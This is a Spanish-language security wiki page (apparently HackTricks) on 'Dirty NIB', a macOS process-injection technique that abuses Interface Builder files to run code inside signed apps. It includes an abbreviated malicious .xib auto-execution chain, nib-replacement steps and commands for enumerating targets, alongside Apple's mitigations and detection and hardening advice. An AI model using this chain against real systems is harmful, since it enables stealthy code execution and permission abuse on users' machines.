# <span class="translation-source-anchor" id="macos-dirty-nib"></span>NIB sucio en macOS

{{#include ../../../banners/hacktricks-training.md}}

NIB sucio se refiere al abuso de archivos de Interface Builder (.xib/.nib) dentro del paquete de una app de macOS firmada para ejecutar lógica controlada por un atacante dentro del proceso objetivo y, de ese modo, heredar sus derechos y permisos de TCC. Esta técnica fue documentada originalmente por xpn (MDSec) y posteriormente generalizada y ampliada considerablemente por Sector7, quien también abordó las medidas de mitigación de Apple en macOS 13 Ventura y macOS 14 Sonoma.<sup>[[1]](#references)[[2]](#references)</sup> Para obtener contexto y análisis detallados, consulta las referencias al final.

> En resumen
> • Antes de macOS 13 Ventura: reemplazar el MainMenu.nib de un paquete (u otro nib cargado al inicio) podía lograr de forma fiable la inyección de procesos y, a menudo, la escalada de privilegios.  
> • Desde macOS 13 (Ventura), y con mejoras en macOS 14 (Sonoma): la verificación profunda en el primer inicio, la protección de paquetes, las restricciones de lanzamiento y el nuevo permiso de TCC «Gestión de apps» impiden en gran medida que apps no relacionadas manipulen nibs después del lanzamiento. Los ataques aún pueden ser viables en casos específicos (p. ej., herramientas del mismo desarrollador que modifican sus propias apps, o terminales a las que el usuario concedió Gestión de apps o Acceso total al disco).

## <span class="translation-source-anchor" id="what-are-nibxib-files"></span>Qué son los archivos NIB/XIB

Los archivos nib (abreviatura de NeXT Interface Builder) son grafos de objetos de interfaz de usuario serializados que utilizan las apps de AppKit. Xcode moderno almacena archivos .xib XML editables, que se compilan en .nib durante la compilación. Una app típica carga su interfaz principal mediante `NSApplicationMain()`, que lee la clave `NSMainNibFile` del Info.plist de la app e instancia el grafo de objetos en tiempo de ejecución.

Puntos clave que hacen posible el ataque:
- La carga de NIB instancia clases Objective‑C arbitrarias sin exigir que se ajusten a NSSecureCoding (el cargador de nibs de Apple recurre a `init`/`initWithFrame:` cuando `initWithCoder:` no está disponible).
- Se pueden abusar de los enlaces de Cocoa para invocar métodos durante la instanciación de los nibs, incluidas llamadas encadenadas que no requieren interacción del usuario.


## <span class="translation-source-anchor" id="dirty-nib-injection-process-attacker-view"></span>Proceso de inyección de NIB sucio (perspectiva del atacante)

El flujo clásico anterior a Ventura:
1) Crear un .xib malicioso
- Añadir un objeto `NSAppleScript` (u otras clases «gadget», como `NSTask`).
- Añadir un `NSTextField` cuyo título contenga la carga útil (p. ej., AppleScript o argumentos de comandos).
- Añadir uno o más objetos `NSMenuItem` conectados mediante enlaces para invocar métodos en el objeto objetivo.

2) Activar automáticamente sin clics del usuario
- Usar enlaces para establecer el destino y el selector de un elemento de menú y, a continuación, invocar el método privado `_corePerformAction` para que la acción se ejecute automáticamente al cargarse el nib. Así se elimina la necesidad de que el usuario haga clic en un botón.

Ejemplo mínimo de una cadena de activación automática dentro de un .xib (abreviado para mayor claridad):
```xml
<objects>
  <customObject id="A1" customClass="NSAppleScript"/>
  <textField id="A2" title="display dialog \"PWND\""/>
  <!-- Menu item that will call -initWithSource: on NSAppleScript with A2.title -->
  <menuItem id="C1">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="initWithSource:"/>
      <binding name="Argument" destination="A2" keyPath="title"/>
    </connections>
  </menuItem>
  <!-- Menu item that will call -executeAndReturnError: on NSAppleScript -->
  <menuItem id="C2">
    <connections>
      <binding name="target" destination="A1"/>
      <binding name="selector" keyPath="executeAndReturnError:"/>
    </connections>
  </menuItem>
  <!-- Triggers that auto‑press the above menu items at load time -->
  <menuItem id="T1"><connections><binding keyPath="_corePerformAction" destination="C1"/></connections></menuItem>
  <menuItem id="T2"><connections><binding keyPath="_corePerformAction" destination="C2"/></connections></menuItem>
</objects>
```
Esto permite ejecutar cualquier AppleScript en el proceso objetivo al cargarse el nib.<sup>[[1]](#references)</sup> Las cadenas avanzadas pueden:
- Instanciar clases arbitrarias de AppKit (p. ej., `NSTask`) y llamar a métodos sin argumentos como `-launch`.
- Llamar a selectores arbitrarios con argumentos de objeto mediante el truco de enlace anterior.
- Cargar AppleScriptObjC.framework para enlazar con Objective-C e incluso llamar a API de C específicas.
- En sistemas antiguos que todavía incluyen Python.framework, enlazar con Python y luego usar `ctypes` para llamar a funciones de C arbitrarias (investigación de Sector7).<sup>[[2]](#references)</sup>

3) Reemplazar el nib de la app
- Copiar target.app a una ubicación con permisos de escritura, reemplazar, por ejemplo, `Contents/Resources/MainMenu.nib` por el nib malicioso y ejecutar target.app. Antes de Ventura, tras una evaluación única de Gatekeeper, los siguientes inicios solo realizaban comprobaciones superficiales de la firma, por lo que los recursos no ejecutables (como .nib) no se volvían a validar.

Carga útil de AppleScript de ejemplo para una prueba visible:
```applescript
set theDialogText to "PWND"
display dialog theDialogText
```


## <span class="translation-source-anchor" id="modern-macos-protections-venturamontereysonomasequoia"></span>Protecciones modernas de macOS (Ventura/Monterey/Sonoma/Sequoia)

Apple introdujo varias mitigaciones sistémicas que reducen drásticamente la viabilidad de Dirty NIB en las versiones modernas de macOS:<sup>[[2]](#references)</sup>
- Verificación profunda en el primer inicio y protección del paquete (macOS 13 Ventura)
  - En la primera ejecución de cualquier app (en cuarentena o no), una comprobación exhaustiva de la firma abarca todos los recursos del paquete. Después, el paquete queda protegido: solo las apps del mismo desarrollador (o las autorizadas explícitamente por la app) pueden modificar su contenido. Otras apps necesitan el nuevo permiso de TCC «Gestión de apps» para escribir en el paquete de otra app.
- Restricciones de inicio (macOS 13 Ventura)
  - Las apps incluidas con el sistema o de Apple no se pueden copiar a otra ubicación y ejecutar; esto acaba con el método de «copiar a /tmp, modificar y ejecutar» para las apps del sistema.
- Mejoras en macOS 14 Sonoma
  - Apple reforzó la Gestión de apps y corrigió vulnerabilidades conocidas (p. ej., CVE‑2023‑40450) señaladas por Sector7. Python.framework se eliminó anteriormente (macOS 12.3), lo que interrumpió algunas cadenas de escalada de privilegios.
- Cambios en Gatekeeper y la cuarentena
  - Para un análisis más amplio de Gatekeeper, la procedencia y los cambios en la evaluación que afectaron a esta técnica, consulta la página indicada a continuación.

> Implicación práctica
> • En Ventura y versiones posteriores, por lo general no puedes modificar el .nib de una app de terceros, a menos que tu proceso tenga el permiso de Gestión de apps o esté firmado con el mismo ID de equipo que la app de destino (p. ej., herramientas de desarrollo).  
> • Conceder a los shells o terminales el permiso de Gestión de apps o Acceso total al disco vuelve a abrir, en la práctica, esta superficie de ataque para cualquier cosa que pueda ejecutar código en el contexto de ese terminal.


### <span class="translation-source-anchor" id="addressing-launch-constraints"></span>Cómo abordar las restricciones de inicio

Las restricciones de inicio impiden ejecutar muchas apps de Apple desde ubicaciones no predeterminadas a partir de Ventura. Si dependías de flujos de trabajo anteriores a Ventura, como copiar una app de Apple a un directorio temporal, modificar `MainMenu.nib` y ejecutarla, ten en cuenta que eso fallará en la versión 13.0 o posterior.


## <span class="translation-source-anchor" id="enumerating-targets-and-nibs-useful-for-research--legacy-systems"></span>Enumerar destinos y nibs (útil para investigación o sistemas antiguos)

- Localizar apps cuya interfaz de usuario se basa en archivos nib:
```bash
find /Applications -maxdepth 2 -name Info.plist -exec sh -c \
  'for p; do if /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" >/dev/null 2>&1; \
   then echo "[+] $(dirname "$p") uses NSMainNibFile=$( /usr/libexec/PlistBuddy -c "Print :NSMainNibFile" "$p" )"; fi; done' sh {} +
```
- Buscar recursos nib candidatos dentro de un paquete:
```bash
find target.app -type f \( -name "*.nib" -o -name "*.xib" \) -print
```
- Validar las firmas de código en profundidad (fallará si has manipulado recursos y no has vuelto a firmar):
```bash
codesign --verify --deep --strict --verbose=4 target.app
```

> Nota: En las versiones modernas de macOS, la protección de paquetes/TCC también te impedirá escribir en el paquete de otra app sin la autorización adecuada.


## <span class="translation-source-anchor" id="detection-and-dfir-tips"></span>Consejos de detección y DFIR

- Supervisión de la integridad de los archivos de recursos del paquete
  - Vigila los cambios de mtime/ctime en `Contents/Resources/*.nib` y otros recursos no ejecutables de las apps instaladas.
- Registros unificados y comportamiento de los procesos
  - Supervisa la ejecución inesperada de AppleScript dentro de apps con interfaz gráfica y los procesos que carguen AppleScriptObjC o Python.framework. Ejemplo:
    ```bash
    log stream --info --predicate 'processImagePath CONTAINS[cd] ".app/Contents/MacOS/" AND (eventMessage CONTAINS[cd] "AppleScript" OR eventMessage CONTAINS[cd] "loadAppleScriptObjectiveCScripts")'
    ```
- Evaluaciones proactivas
  - Ejecuta periódicamente `codesign --verify --deep` en las apps críticas para garantizar que sus recursos permanezcan intactos.
- Contexto de privilegios
  - Audita quién o qué tiene permisos de TCC para “Gestión de apps” o Acceso total al disco (especialmente los terminales y los agentes de administración). Retirar estos permisos de los shells de propósito general evita que se vuelva a habilitar fácilmente la manipulación al estilo Dirty NIB.


## <span class="translation-source-anchor" id="defensive-hardening-developers-and-defenders"></span>Refuerzo de la seguridad (desarrolladores y defensores)

- Da preferencia a las interfaces de usuario programáticas o limita lo que se instancia desde archivos nib. Evita incluir clases con amplios privilegios (p. ej., `NSTask`) en los grafos nib y evita enlaces que invoquen indirectamente selectores en objetos arbitrarios.
- Adopta el entorno de ejecución reforzado con Validación de bibliotecas (ya es lo habitual en las apps modernas). Aunque esto no detiene por sí solo la inyección de nib, bloquea la carga sencilla de código nativo y obliga a los atacantes a usar cargas útiles basadas únicamente en scripts.
- No solicites ni dependas de permisos amplios de Gestión de apps en herramientas de propósito general. Si MDM requiere Gestión de apps, separa ese contexto de los shells controlados por el usuario.
- Verifica regularmente la integridad del paquete de tu app y asegúrate de que sus mecanismos de actualización puedan reparar automáticamente los recursos del paquete.


## <span class="translation-source-anchor" id="related-reading-in-hacktricks"></span>Lecturas relacionadas en HackTricks

Más información sobre Gatekeeper, la cuarentena y los cambios de procedencia que afectan a esta técnica:

{{#ref}}
../macos-security-protections/macos-gatekeeper.md
{{#endref}}


## <span class="translation-source-anchor" id="references"></span>Referencias

- [1] [xpn – DirtyNIB (publicación original con un ejemplo de Pages)](https://blog.xpnsec.com/dirtynib/)
- [2] [Sector7 – Hacer visible la inyección de procesos: explotación de todas las apps de macOS mediante archivos nib (5 de abril de 2024)](https://sector7.computest.nl/post/2024-04-bringing-process-injection-into-view-exploiting-all-macos-apps-using-nib-files/)

{{#include ../../../banners/hacktricks-training.md}}
